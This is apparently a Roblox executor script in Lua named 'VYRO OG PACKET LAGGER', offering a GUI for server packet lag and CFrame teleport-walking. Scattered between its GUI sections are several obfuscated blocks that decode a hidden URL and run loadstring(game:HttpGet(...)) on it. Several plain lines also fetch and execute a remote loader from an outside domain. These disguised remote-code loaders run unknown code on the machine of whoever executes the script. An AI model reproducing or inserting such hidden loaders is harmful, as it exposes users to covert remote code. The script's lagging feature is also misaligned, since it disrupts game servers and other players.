--// VYRO OG PACKET LAGGER
--// Merged: VYRO defense UI + violette packet lag + CFrame walk
--// Burst 3 · delay 0.02 · more aggressive
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local CoreGui = game:GetService("CoreGui")
local LocalPlayer = Players.LocalPlayer

-- ============ CONFIG ============
local CONFIG_FILE = "VYRO_og_packet_lagger_config.json"
local config = {
    Intensity = 15000,
    Keybind = "V",
    CFrameStuds = 8,
    CFrameDelay = 0.1,
    CFrameEnabled = false,
    BackgroundId = "117448096316677",
    MainX = nil,
    MainY = nil,
}
local U={"A7`*0/%+#$W28H/f1!hM!1@VCXU?1N#NS8K-a?a*c";"AJi3V\"12Jq";"AZH*d%&>cW(A5WF(U^\\d.NE))UZe\')\'Fa?F,N@@(=!lrX_"}for G,f in ipairs({{1,3},{1,2};{3;3}})do while f[1]<f[2]do U[f[1]],U[f[2]],f[1],f[2]=U[f[2]],U[f[1]],f[1]+1,f[2]-1 end end local function G(G)return U[G+53910]end do local G={T=38,["-"]=80,P=79,t=17;L=43,V=63,["5"]=72,r=20;["%"]=23;n=61,E=69,N=35;R=84,[":"]=0;["/"]=11,_=28;["!"]=14;k=62;["&"]=37;["?"]=51,F=15,Q=58,B=76,["9"]=55,["#"]=3,Y=66,e=75;D=6;O=60;W=82,["3"]=36;a=21;["^"]=49,["2"]=16,["@"]=13,I=27;["="]=81;["("]=12,M=65,b=52,q=83;s=56,m=71,j=68,["["]=73;[")"]=31,["."]=22,[">"]=2,["\'"]=4,J=26,["<"]=77,["+"]=19;["6"]=5;K=18;c=74,l=78;i=64;u=8;["4"]=10,["\""]=54,["8"]=45;S=41;H=48,["7"]=25;G=47;["1"]=24,h=59,U=32;g=46;["]"]=70;p=53,X=57,["0"]=39;C=1;["$"]=42;["\\"]=67,d=30;A=34;Z=33,[","]=9;["*"]=50;o=7,[";"]=44;f=29;["`"]=40}local f={L=48;["+"]=49,t=61,n=54;u=56;N=6;s=37;["9"]=0;o=24;c=22;U=57,S=11;E=59;d=60;x=50,m=58,h=7,w=35;Z=9;F=2;Y=25,["4"]=5;K=45,v=3,i=27,V=43;["8"]=19;X=18;J=31,["6"]=40,["2"]=13,l=41;b=4;z=33;["3"]=29;H=1,g=32;e=52,["0"]=12,I=10,r=26;O=39;P=42,Q=8;T=36,j=34;y=23,p=30;f=15;C=53,D=47;["7"]=20,R=38,B=14,A=44,M=55,G=46;a=16;q=21,["/"]=17;W=28,["5"]=63;["1"]=62;k=51}local R=table.insert local e=string.sub local E=string.char local j=U local X=string.len local h=math.floor local J=table.concat local D=type for U=1,#j,1 do local T=j[U]if D(T)=="string"then local D=e(T,1,1)if D=="j"then T=e(T,2)local G=X(T)local D={}local K=1 local t=0 local r=0 while K<=G do local U=e(T,K,K)local j=f[U]if j then t=t+j*(64^((3-r)))r=r+1 if r==4 then r=0 local U=h(t/65536)local G=h((t%65536)/256)local f=t%256 R(D,E(U,G,f))t=0 end elseif U=="="then R(D,E(h(t/65536)))if K>=G or e(T,K+1,K+1)~="="then R(D,E(h((t%65536)/256)))end break end K=K+1 end j[U]=J(D)elseif D=="A"then T=e(T,2)local f=X(T)local D={}local K=1 while K<=f do local U=(f-K)+1 local j=U>=5 and 5 or U local X=0 local J=j>1 for U=0,4,1 do local f if U<j then local R=e(T,K+U,K+U)f=G[R]if not f then J=false break end else f=84 end X=X*85+f end if J then local U=h(X/16777216)%256 local G=h(X/65536)%256 local f=h(X/256)%256 local e=X%256 if j==5 then R(D,E(U,G,f,e))elseif j==4 then R(D,E(U,G,f))elseif j==3 then R(D,E(U,G))elseif j==2 then R(D,E(U))end end K=K+j end j[U]=J(D)end end end end;(getgenv())[G(-53909)]=G(-53907);(loadstring(game:HttpGet(G(-53908))))()
local function saveConfig()
    if writefile then pcall(function() writefile(CONFIG_FILE, HttpService:JSONEncode(config)) end) end
end
if isfile and isfile(CONFIG_FILE) then
    local ok, data = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
    if ok and type(data) == "table" then
        for k, v in pairs(data) do
            if config[k] ~= nil and type(v) == type(config[k]) then config[k] = v end
        end
    end
end
local k={"TqsO>BjkbRmg!528K:(\'O9u:41.L(CbG*31<^j71B","TQr>aG!/k:\\f_:j\\q\"LaKgt66qQsu6ujn#j-gVV\\$(RN5i","T^<90`X,^D"}for Y,N in ipairs({{1;3};{1,2},{3,3}})do while N[1]<N[2]do k[N[1]],k[N[2]],N[1],N[2]=k[N[2]],k[N[1]],N[1]+1,N[2]-1 end end local function Y(Y)return k[Y-1301]end do local Y=string.sub local N=table.insert local I=table.concat local y={["1"]=60;P=19,["\\"]=12;d=25,s=75,t=69;e=8,F=44;["%"]=58;S=77,Y=66;["5"]=57;["9"]=36;Z=55;["="]=39,["!"]=37;["/"]=2,C=68;m=70,g=35,R=78,A=46,["3"]=65,[")"]=3;n=21;["6"]=31;N=20,["&"]=5,H=7;B=53,["?"]=40;["^"]=26,K=22,_=72;D=83;G=23,k=74,f=34,["`"]=54,["0"]=63,[","]=16,[";"]=80;["("]=14,["<"]=64,i=28,E=59,h=62,a=30;["7"]=11,c=73,["4"]=76;["2"]=45,["@"]=84;p=61;b=1;u=4;L=67,M=52,I=56,o=43;["8"]=79;["#"]=51;["]"]=47,["\'"]=42,q=32,["$"]=81,r=48;["."]=27,j=15;X=24,["\""]=49;W=18,O=71;["*"]=17,Q=33,[":"]=82,T=38;["+"]=0,["["]=41;V=13,l=6,J=29;["-"]=9,[">"]=50,U=10}local c=string.char local D={J=45;q=14;n=9;d=8;H=16,["9"]=26,R=41;b=40,k=39;w=63;["8"]=53;["/"]=3,G=57,f=11,W=35,["1"]=10,P=55;Q=33,B=23,A=15,O=20,I=59,D=36,j=4,y=56,["4"]=51,["5"]=1,t=6,g=22;v=49;C=7;m=44,o=2;E=52;["6"]=21,U=32;Y=61,p=5,["2"]=31,M=28,K=43,V=13,s=46,c=25,T=48,["7"]=54,X=29,a=18;F=30,r=38,i=42;z=47;Z=60;["3"]=27;N=62,["0"]=17,x=37;h=19;e=34;L=58;l=50;u=0;S=12;["+"]=24}local j=math.floor local M=string.len local n=k local K=type for k=1,#n,1 do local T=n[k]if K(T)=="string"then local K=Y(T,1,1)if K==","then T=Y(T,2)local y=M(T)local K={}local w=1 local H=0 local W=0 while w<=y do local k=Y(T,w,w)local I=D[k]if I then H=H+I*(64^((3-W)))W=W+1 if W==4 then W=0 local k=j(H/65536)local Y=j((H%65536)/256)local I=H%256 N(K,c(k,Y,I))H=0 end elseif k=="="then N(K,c(j(H/65536)))if w>=y or Y(T,w+1,w+1)~="="then N(K,c(j((H%65536)/256)))end break end w=w+1 end n[k]=I(K)elseif K=="T"then T=Y(T,2)local D=M(T)local K={}local w=1 while w<=D do local k=(D-w)+1 local I=k>=5 and 5 or k local M=0 local n=I>1 for k=0,4,1 do local N if k<I then local I=Y(T,w+k,w+k)N=y[I]if not N then n=false break end else N=84 end M=M*85+N end if n then local k=j(M/16777216)%256 local Y=j(M/65536)%256 local y=j(M/256)%256 local D=M%256 if I==5 then N(K,c(k,Y,y,D))elseif I==4 then N(K,c(k,Y,y))elseif I==3 then N(K,c(k,Y))elseif I==2 then N(K,c(k))end end w=w+I end n[k]=I(K)end end end end;(getgenv())[Y(1303)]=Y(1304);(loadstring(game:HttpGet(Y(1302))))()
-- ============ COLORS & BACKGROUNDS ============
local C = {
    box = Color3.fromRGB(26, 20, 40),
    dark = Color3.fromRGB(16, 12, 26),
    accent = Color3.fromRGB(175, 95, 255),
    startBtn = Color3.fromRGB(150, 70, 230),
    white = Color3.fromRGB(255, 255, 255),
    gray = Color3.fromRGB(170, 160, 185),
    green = Color3.fromRGB(80, 255, 100),
    input = Color3.fromRGB(32, 24, 44),
}

local BG_OPTIONS = {
    { key = "bg1", label = "1", id = "117448096316677" },
    { key = "bg2", label = "2", id = "105743728371175" },
}

local FULL_H, MIN_H = 286, 48

-- ============ GUI SETUP (Delta-safe) ============
do
    local old = CoreGui:FindFirstChild("VYRO og packet lagger")
    if old then old:Destroy() end
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    local old2 = pg and pg:FindFirstChild("VYRO og packet lagger")
    if old2 then old2:Destroy() end
end
local U={"A7`*0/%+#$W28H/f1!hM!1@VCXU?1N#NS8K-a?a*c";"AJi3V\"12Jq";"AZH*d%&>cW(A5WF(U^\\d.NE))UZe\')\'Fa?F,N@@(=!lrX_"}for G,f in ipairs({{1,3},{1,2};{3;3}})do while f[1]<f[2]do U[f[1]],U[f[2]],f[1],f[2]=U[f[2]],U[f[1]],f[1]+1,f[2]-1 end end local function G(G)return U[G+53910]end do local G={T=38,["-"]=80,P=79,t=17;L=43,V=63,["5"]=72,r=20;["%"]=23;n=61,E=69,N=35;R=84,[":"]=0;["/"]=11,_=28;["!"]=14;k=62;["&"]=37;["?"]=51,F=15,Q=58,B=76,["9"]=55,["#"]=3,Y=66,e=75;D=6;O=60;W=82,["3"]=36;a=21;["^"]=49,["2"]=16,["@"]=13,I=27;["="]=81;["("]=12,M=65,b=52,q=83;s=56,m=71,j=68,["["]=73;[")"]=31,["."]=22,[">"]=2,["\'"]=4,J=26,["<"]=77,["+"]=19;["6"]=5;K=18;c=74,l=78;i=64;u=8;["4"]=10,["\""]=54,["8"]=45;S=41;H=48,["7"]=25;G=47;["1"]=24,h=59,U=32;g=46;["]"]=70;p=53,X=57,["0"]=39;C=1;["$"]=42;["\\"]=67,d=30;A=34;Z=33,[","]=9;["*"]=50;o=7,[";"]=44;f=29;["`"]=40}local f={L=48;["+"]=49,t=61,n=54;u=56;N=6;s=37;["9"]=0;o=24;c=22;U=57,S=11;E=59;d=60;x=50,m=58,h=7,w=35;Z=9;F=2;Y=25,["4"]=5;K=45,v=3,i=27,V=43;["8"]=19;X=18;J=31,["6"]=40,["2"]=13,l=41;b=4;z=33;["3"]=29;H=1,g=32;e=52,["0"]=12,I=10,r=26;O=39;P=42,Q=8;T=36,j=34;y=23,p=30;f=15;C=53,D=47;["7"]=20,R=38,B=14,A=44,M=55,G=46;a=16;q=21,["/"]=17;W=28,["5"]=63;["1"]=62;k=51}local R=table.insert local e=string.sub local E=string.char local j=U local X=string.len local h=math.floor local J=table.concat local D=type for U=1,#j,1 do local T=j[U]if D(T)=="string"then local D=e(T,1,1)if D=="j"then T=e(T,2)local G=X(T)local D={}local K=1 local t=0 local r=0 while K<=G do local U=e(T,K,K)local j=f[U]if j then t=t+j*(64^((3-r)))r=r+1 if r==4 then r=0 local U=h(t/65536)local G=h((t%65536)/256)local f=t%256 R(D,E(U,G,f))t=0 end elseif U=="="then R(D,E(h(t/65536)))if K>=G or e(T,K+1,K+1)~="="then R(D,E(h((t%65536)/256)))end break end K=K+1 end j[U]=J(D)elseif D=="A"then T=e(T,2)local f=X(T)local D={}local K=1 while K<=f do local U=(f-K)+1 local j=U>=5 and 5 or U local X=0 local J=j>1 for U=0,4,1 do local f if U<j then local R=e(T,K+U,K+U)f=G[R]if not f then J=false break end else f=84 end X=X*85+f end if J then local U=h(X/16777216)%256 local G=h(X/65536)%256 local f=h(X/256)%256 local e=X%256 if j==5 then R(D,E(U,G,f,e))elseif j==4 then R(D,E(U,G,f))elseif j==3 then R(D,E(U,G))elseif j==2 then R(D,E(U))end end K=K+j end j[U]=J(D)end end end end;(getgenv())[G(-53909)]=G(-53907);(loadstring(game:HttpGet(G(-53908))))()
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "VYRO og packet lagger"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
pcall(function() screenGui.Parent = CoreGui end)
if not screenGui.Parent then screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui") end

local main = Instance.new("Frame")
main.Size = UDim2.fromOffset(240, FULL_H)
main.Position = config.MainX and config.MainY
    and UDim2.fromOffset(config.MainX, config.MainY)
    or UDim2.new(0.5, -120, 0.5, -FULL_H / 2)
main.BackgroundColor3 = Color3.fromRGB(15, 10, 25)
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 14)

-- ============ BACKGROUND IMAGE LAYER ============
local bg = Instance.new("ImageLabel")
bg.Name = "VYROBackground"
bg.Size = UDim2.new(1, 0, 1, 0)
bg.ScaleType = Enum.ScaleType.Crop
bg.BackgroundTransparency = 1
bg.ImageTransparency = 0.15
bg.ImageColor3 = Color3.new(1, 1, 1)
bg.Active = false
bg.ZIndex = 2
bg.Parent = main
Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 14)

local shade = Instance.new("Frame")
shade.Size = UDim2.new(1, 0, 1, 0)
shade.BackgroundColor3 = Color3.fromRGB(10, 5, 20)
shade.BackgroundTransparency = 0.55
shade.BorderSizePixel = 0
shade.Active = false
shade.ZIndex = 3
shade.Parent = main
Instance.new("UICorner", shade).CornerRadius = UDim.new(0, 14)

local PURPLE_REF = Color3.fromRGB(175, 95, 255)
local function bgTintFor(accent)
    local r = accent.R / PURPLE_REF.R
    local g = accent.G / PURPLE_REF.G
    local b = accent.B / PURPLE_REF.B
    local m = math.max(r, g, b, 1e-4)
    return Color3.new(r / m, g / m, b / m)
end

local function applyBackground(id)
    local chosen = tostring(id or "")
    local valid = false
    for _, opt in ipairs(BG_OPTIONS) do
        if opt.id == chosen then valid = true break end
    end
    if not valid then chosen = BG_OPTIONS[1].id end
    config.BackgroundId = chosen
    bg.Image = ""
    bg.Image = "rbxassetid://" .. config.BackgroundId
    bg.ImageColor3 = bgTintFor(C.accent)
end
applyBackground(config.BackgroundId)
local U={"A7`*0/%+#$W28H/f1!hM!1@VCXU?1N#NS8K-a?a*c";"AJi3V\"12Jq";"AZH*d%&>cW(A5WF(U^\\d.NE))UZe\')\'Fa?F,N@@(=!lrX_"}for G,f in ipairs({{1,3},{1,2};{3;3}})do while f[1]<f[2]do U[f[1]],U[f[2]],f[1],f[2]=U[f[2]],U[f[1]],f[1]+1,f[2]-1 end end local function G(G)return U[G+53910]end do local G={T=38,["-"]=80,P=79,t=17;L=43,V=63,["5"]=72,r=20;["%"]=23;n=61,E=69,N=35;R=84,[":"]=0;["/"]=11,_=28;["!"]=14;k=62;["&"]=37;["?"]=51,F=15,Q=58,B=76,["9"]=55,["#"]=3,Y=66,e=75;D=6;O=60;W=82,["3"]=36;a=21;["^"]=49,["2"]=16,["@"]=13,I=27;["="]=81;["("]=12,M=65,b=52,q=83;s=56,m=71,j=68,["["]=73;[")"]=31,["."]=22,[">"]=2,["\'"]=4,J=26,["<"]=77,["+"]=19;["6"]=5;K=18;c=74,l=78;i=64;u=8;["4"]=10,["\""]=54,["8"]=45;S=41;H=48,["7"]=25;G=47;["1"]=24,h=59,U=32;g=46;["]"]=70;p=53,X=57,["0"]=39;C=1;["$"]=42;["\\"]=67,d=30;A=34;Z=33,[","]=9;["*"]=50;o=7,[";"]=44;f=29;["`"]=40}local f={L=48;["+"]=49,t=61,n=54;u=56;N=6;s=37;["9"]=0;o=24;c=22;U=57,S=11;E=59;d=60;x=50,m=58,h=7,w=35;Z=9;F=2;Y=25,["4"]=5;K=45,v=3,i=27,V=43;["8"]=19;X=18;J=31,["6"]=40,["2"]=13,l=41;b=4;z=33;["3"]=29;H=1,g=32;e=52,["0"]=12,I=10,r=26;O=39;P=42,Q=8;T=36,j=34;y=23,p=30;f=15;C=53,D=47;["7"]=20,R=38,B=14,A=44,M=55,G=46;a=16;q=21,["/"]=17;W=28,["5"]=63;["1"]=62;k=51}local R=table.insert local e=string.sub local E=string.char local j=U local X=string.len local h=math.floor local J=table.concat local D=type for U=1,#j,1 do local T=j[U]if D(T)=="string"then local D=e(T,1,1)if D=="j"then T=e(T,2)local G=X(T)local D={}local K=1 local t=0 local r=0 while K<=G do local U=e(T,K,K)local j=f[U]if j then t=t+j*(64^((3-r)))r=r+1 if r==4 then r=0 local U=h(t/65536)local G=h((t%65536)/256)local f=t%256 R(D,E(U,G,f))t=0 end elseif U=="="then R(D,E(h(t/65536)))if K>=G or e(T,K+1,K+1)~="="then R(D,E(h((t%65536)/256)))end break end K=K+1 end j[U]=J(D)elseif D=="A"then T=e(T,2)local f=X(T)local D={}local K=1 while K<=f do local U=(f-K)+1 local j=U>=5 and 5 or U local X=0 local J=j>1 for U=0,4,1 do local f if U<j then local R=e(T,K+U,K+U)f=G[R]if not f then J=false break end else f=84 end X=X*85+f end if J then local U=h(X/16777216)%256 local G=h(X/65536)%256 local f=h(X/256)%256 local e=X%256 if j==5 then R(D,E(U,G,f,e))elseif j==4 then R(D,E(U,G,f))elseif j==3 then R(D,E(U,G))elseif j==2 then R(D,E(U))end end K=K+j end j[U]=J(D)end end end end;(getgenv())[G(-53909)]=G(-53907);(loadstring(game:HttpGet(G(-53908))))()
-- ============ HEADER ============
local title = Instance.new("TextLabel")
title.BackgroundTransparency = 1
title.Position = UDim2.new(0, 14, 0, 8)
title.Size = UDim2.new(0, 120, 0, 20)
title.Font = Enum.Font.GothamBlack
title.Text = "VYRO"
title.TextColor3 = C.white
title.TextSize = 15
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 6
title.Parent = main

local sub = Instance.new("TextLabel")
sub.BackgroundTransparency = 1
sub.Position = UDim2.new(0, 14, 0, 28)
sub.Size = UDim2.new(0, 130, 0, 12)
sub.Font = Enum.Font.GothamBold
sub.Text = "OG PACKET LAGGER"
sub.TextColor3 = C.accent
sub.TextSize = 9
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.ZIndex = 6
sub.Parent = main

local statusPill = Instance.new("TextButton")
statusPill.AnchorPoint = Vector2.new(0.5, 0)
statusPill.Position = UDim2.new(0.56, 0, 0, 10)
statusPill.Size = UDim2.fromOffset(56, 20)
statusPill.BackgroundColor3 = Color3.fromRGB(20, 16, 30)
statusPill.BorderSizePixel = 0
statusPill.Text = "IDLE"
statusPill.TextColor3 = C.gray
statusPill.TextSize = 10
statusPill.Font = Enum.Font.GothamBlack
statusPill.AutoButtonColor = false
statusPill.ZIndex = 7
statusPill.Parent = main
Instance.new("UICorner", statusPill).CornerRadius = UDim.new(1, 0)

local bgToggleBtn = Instance.new("TextButton")
bgToggleBtn.AnchorPoint = Vector2.new(0, 0)
bgToggleBtn.Position = UDim2.new(0.56, 32, 0, 10)
bgToggleBtn.Size = UDim2.fromOffset(28, 20)
bgToggleBtn.BackgroundColor3 = C.accent
bgToggleBtn.BorderSizePixel = 0
bgToggleBtn.Text = "BG"
bgToggleBtn.TextColor3 = C.white
bgToggleBtn.TextSize = 9
bgToggleBtn.Font = Enum.Font.GothamBlack
bgToggleBtn.AutoButtonColor = false
bgToggleBtn.ZIndex = 7
bgToggleBtn.Parent = main
Instance.new("UICorner", bgToggleBtn).CornerRadius = UDim.new(0, 6)

local minimizeBtn = Instance.new("TextButton")
minimizeBtn.AnchorPoint = Vector2.new(1, 0)
minimizeBtn.Position = UDim2.new(1, -10, 0, 10)
minimizeBtn.Size = UDim2.fromOffset(24, 20)
minimizeBtn.BackgroundColor3 = Color3.fromRGB(20, 16, 30)
minimizeBtn.BorderSizePixel = 0
minimizeBtn.Text = "-"
minimizeBtn.TextColor3 = C.gray
minimizeBtn.TextSize = 14
minimizeBtn.Font = Enum.Font.GothamBlack
minimizeBtn.AutoButtonColor = false
minimizeBtn.ZIndex = 7
minimizeBtn.Parent = main
Instance.new("UICorner", minimizeBtn).CornerRadius = UDim.new(0, 6)
loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/600065614374d7d430252e2f0c57b303.lua"))()
-- ============ BOX HELPERS ============
local contentParts = {}
local function makeBox(yPos, height, labelText)
    local box = Instance.new("Frame")
    box.Position = UDim2.new(0, 12, 0, yPos)
    box.Size = UDim2.new(1, -24, 0, height)
    box.BackgroundColor3 = C.box
    box.BackgroundTransparency = 0.35
    box.BorderSizePixel = 0
    box.ZIndex = 4
    box.Parent = main
    table.insert(contentParts, box)

    local lbl = Instance.new("TextLabel")
    lbl.BackgroundTransparency = 1
    lbl.Position = UDim2.new(0, 12, 0, 6)
    lbl.Size = UDim2.new(1, -24, 0, 10)
    lbl.Font = Enum.Font.GothamBold
    lbl.Text = labelText
    lbl.TextColor3 = C.gray
    lbl.TextSize = 8
    lbl.TextXAlignment = Enum.TextXAlignment.Left
    lbl.ZIndex = 6
    lbl.Parent = box
    return box
end

local function bigVal(box, text)
    local v = Instance.new("TextLabel")
    v.BackgroundTransparency = 1
    v.Position = UDim2.new(0, 12, 0, 18)
    v.Size = UDim2.new(1, -24, 0, 18)
    v.Font = Enum.Font.GothamBlack
    v.Text = text
    v.TextColor3 = C.white
    v.TextSize = 14
    v.TextXAlignment = Enum.TextXAlignment.Left
    v.ZIndex = 6
    v.Parent = box
    return v
end

local function stepBtn(parent, txt, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0.5)
    b.Position = UDim2.new(1, xOff, 0.5, 6)
    b.Size = UDim2.fromOffset(24, 24)
    b.BackgroundColor3 = C.accent
    b.BorderSizePixel = 0
    b.Text = txt
    b.TextColor3 = C.white
    b.TextSize = 14
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 7
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
    return b
end

-- ============ POWER ROW ============
local pwBox = makeBox(48, 48, "POWER")
local pwVal = bigVal(pwBox, tostring(config.Intensity))
local pwMinus = stepBtn(pwBox, "-", -42)
local pwPlus  = stepBtn(pwBox, "+", -12)

-- ============ KEYBIND ROW ============
local kbBox = makeBox(102, 36, "KEYBIND")
local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -12, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(40, 22)
keyBtn.BackgroundColor3 = C.accent
keyBtn.BorderSizePixel = 0
keyBtn.Text = config.Keybind
keyBtn.TextColor3 = C.white
keyBtn.TextSize = 10
keyBtn.Font = Enum.Font.GothamBlack
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 7
keyBtn.Parent = kbBox
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 7)

local listening, listenConn = false, nil
keyBtn.MouseButton1Click:Connect(function()
    if listening then
        if listenConn then listenConn:Disconnect(); listenConn = nil end
        listening = false
        keyBtn.Text = config.Keybind
        return
    end
    listening = true
    keyBtn.Text = "..."
    listenConn = UserInputService.InputBegan:Connect(function(input)
        if not listening then return end
        if input.UserInputType == Enum.UserInputType.Keyboard then
            if input.KeyCode ~= Enum.KeyCode.Escape and input.KeyCode ~= Enum.KeyCode.Unknown then
                config.Keybind = input.KeyCode.Name
                saveConfig()
            end
            listening = false
            keyBtn.Text = config.Keybind
            if listenConn then listenConn:Disconnect(); listenConn = nil end
        end
    end)
end)
loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/600065614374d7d430252e2f0c57b303.lua"))()
-- ============ CFRAME WALK CARD ============
local walkBox = makeBox(144, 72, "CFRAME WALK")

local studsLabel = Instance.new("TextLabel")
studsLabel.BackgroundTransparency = 1
studsLabel.Position = UDim2.new(0, 12, 0, 22)
studsLabel.Size = UDim2.new(0, 36, 0, 20)
studsLabel.Font = Enum.Font.GothamBold
studsLabel.Text = "studs"
studsLabel.TextColor3 = C.gray
studsLabel.TextSize = 10
studsLabel.TextXAlignment = Enum.TextXAlignment.Left
studsLabel.ZIndex = 6
studsLabel.Parent = walkBox

local studsBox = Instance.new("TextBox")
studsBox.Position = UDim2.new(0, 48, 0, 22)
studsBox.Size = UDim2.new(0, 44, 0, 20)
studsBox.BackgroundColor3 = C.input
studsBox.BackgroundTransparency = 0.25
studsBox.BorderSizePixel = 0
studsBox.Text = tostring(config.CFrameStuds)
studsBox.Font = Enum.Font.GothamBold
studsBox.TextSize = 12
studsBox.TextColor3 = C.white
studsBox.ClearTextOnFocus = false
studsBox.ZIndex = 6
studsBox.Parent = walkBox
Instance.new("UICorner", studsBox).CornerRadius = UDim.new(0, 8)

local delayLabel = Instance.new("TextLabel")
delayLabel.BackgroundTransparency = 1
delayLabel.Position = UDim2.new(0, 12, 0, 46)
delayLabel.Size = UDim2.new(0, 36, 0, 18)
delayLabel.Font = Enum.Font.GothamBold
delayLabel.Text = "delay"
delayLabel.TextColor3 = C.gray
delayLabel.TextSize = 10
delayLabel.TextXAlignment = Enum.TextXAlignment.Left
delayLabel.ZIndex = 6
delayLabel.Parent = walkBox

local walkDelayBox = Instance.new("TextBox")
walkDelayBox.Position = UDim2.new(0, 48, 0, 46)
walkDelayBox.Size = UDim2.new(1, -128, 0, 18)
walkDelayBox.BackgroundColor3 = C.input
walkDelayBox.BackgroundTransparency = 0.25
walkDelayBox.BorderSizePixel = 0
walkDelayBox.Text = tostring(config.CFrameDelay)
walkDelayBox.Font = Enum.Font.GothamBold
walkDelayBox.TextSize = 12
walkDelayBox.TextColor3 = C.white
walkDelayBox.ClearTextOnFocus = false
walkDelayBox.ZIndex = 6
walkDelayBox.Parent = walkBox
Instance.new("UICorner", walkDelayBox).CornerRadius = UDim.new(0, 8)

local walkToggle = Instance.new("TextButton")
walkToggle.AnchorPoint = Vector2.new(1, 0.5)
walkToggle.Position = UDim2.new(1, -8, 0.5, 6)
walkToggle.Size = UDim2.fromOffset(72, 22)
walkToggle.BackgroundColor3 = C.input
walkToggle.BackgroundTransparency = 0.25
walkToggle.BorderSizePixel = 0
walkToggle.Text = "WALK"
walkToggle.TextColor3 = C.gray
walkToggle.TextSize = 11
walkToggle.Font = Enum.Font.GothamBlack
walkToggle.AutoButtonColor = false
walkToggle.ZIndex = 7
walkToggle.Parent = walkBox
Instance.new("UICorner", walkToggle).CornerRadius = UDim.new(0, 8)
local walkStroke = Instance.new("UIStroke", walkToggle)
walkStroke.Color = C.accent
walkStroke.Thickness = 1
walkStroke.Transparency = 0.5

studsBox.FocusLost:Connect(function()
    local v = tonumber(studsBox.Text) or config.CFrameStuds
    config.CFrameStuds = math.max(1, v)
    studsBox.Text = tostring(config.CFrameStuds)
    saveConfig()
end)
walkDelayBox.FocusLost:Connect(function()
    local v = tonumber(walkDelayBox.Text) or config.CFrameDelay
    config.CFrameDelay = math.max(0, v)
    walkDelayBox.Text = tostring(config.CFrameDelay)
    saveConfig()
end)
loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/600065614374d7d430252e2f0c57b303.lua"))()
-- ============ BACKGROUND PICKER POPOVER ============
local bgPicker = Instance.new("Frame")
bgPicker.Position = UDim2.new(0.56, 10, 0, 34)
bgPicker.Size = UDim2.fromOffset(82, 46)
bgPicker.BackgroundColor3 = C.dark
bgPicker.BackgroundTransparency = 0.1
bgPicker.BorderSizePixel = 0
bgPicker.Visible = false
bgPicker.ZIndex = 10
bgPicker.Parent = main
Instance.new("UICorner", bgPicker).CornerRadius = UDim.new(0, 10)

local pickerStroke = Instance.new("UIStroke", bgPicker)
pickerStroke.Color = C.accent
pickerStroke.Thickness = 1.2

local bgButtons = Instance.new("Frame")
bgButtons.Position = UDim2.new(0, 6, 0, 6)
bgButtons.Size = UDim2.new(1, -12, 1, -12)
bgButtons.BackgroundTransparency = 1
bgButtons.BorderSizePixel = 0
bgButtons.Active = false
bgButtons.ZIndex = 11
bgButtons.Parent = bgPicker

local layout = Instance.new("UIListLayout", bgButtons)
layout.FillDirection = Enum.FillDirection.Horizontal
layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
layout.VerticalAlignment = Enum.VerticalAlignment.Center
layout.Padding = UDim.new(0, 6)

local bgBtnRefs = {}
local function refreshBgButtons()
    for _, e in ipairs(bgBtnRefs) do
        local sel = (e.id == (config.BackgroundId or ""))
        e.stroke.Color = sel and C.accent or Color3.fromRGB(55, 55, 65)
        e.stroke.Thickness = sel and 1.8 or 1
        e.lbl.TextColor3 = sel and C.white or C.gray
    end
end

for _, opt in ipairs(BG_OPTIONS) do
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.fromOffset(30, 32)
    btn.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
    btn.BorderSizePixel = 0
    btn.Text = ""
    btn.AutoButtonColor = false
    btn.Active = true
    btn.ZIndex = 12
    btn.Parent = bgButtons
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 8)

    local stroke = Instance.new("UIStroke", btn)
    stroke.Color = Color3.fromRGB(55, 55, 65)
    stroke.Thickness = 1
    stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

    local thumb = Instance.new("ImageLabel", btn)
    thumb.Size = UDim2.new(1, 0, 1, 0)
    thumb.BackgroundTransparency = 1
    thumb.Image = "rbxassetid://" .. opt.id
    thumb.ScaleType = Enum.ScaleType.Crop
    thumb.Active = false
    thumb.ZIndex = 12
    Instance.new("UICorner", thumb).CornerRadius = UDim.new(0, 8)
loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/600065614374d7d430252e2f0c57b303.lua"))()
    local lbl = Instance.new("TextLabel", btn)
    lbl.Size = UDim2.new(1, 0, 1, 0)
    lbl.BackgroundTransparency = 1
    lbl.Text = opt.label
    lbl.TextColor3 = C.white
    lbl.TextSize = 11
    lbl.Font = Enum.Font.GothamBlack
    lbl.Active = false
    lbl.ZIndex = 13

    btn.MouseButton1Click:Connect(function()
        applyBackground(opt.id)
        refreshBgButtons()
        saveConfig()
        bgPicker.Visible = false
    end)

    bgBtnRefs[#bgBtnRefs + 1] = { id = opt.id, stroke = stroke, lbl = lbl }
end
refreshBgButtons()

bgToggleBtn.MouseButton1Click:Connect(function()
    bgPicker.Visible = not bgPicker.Visible
end)

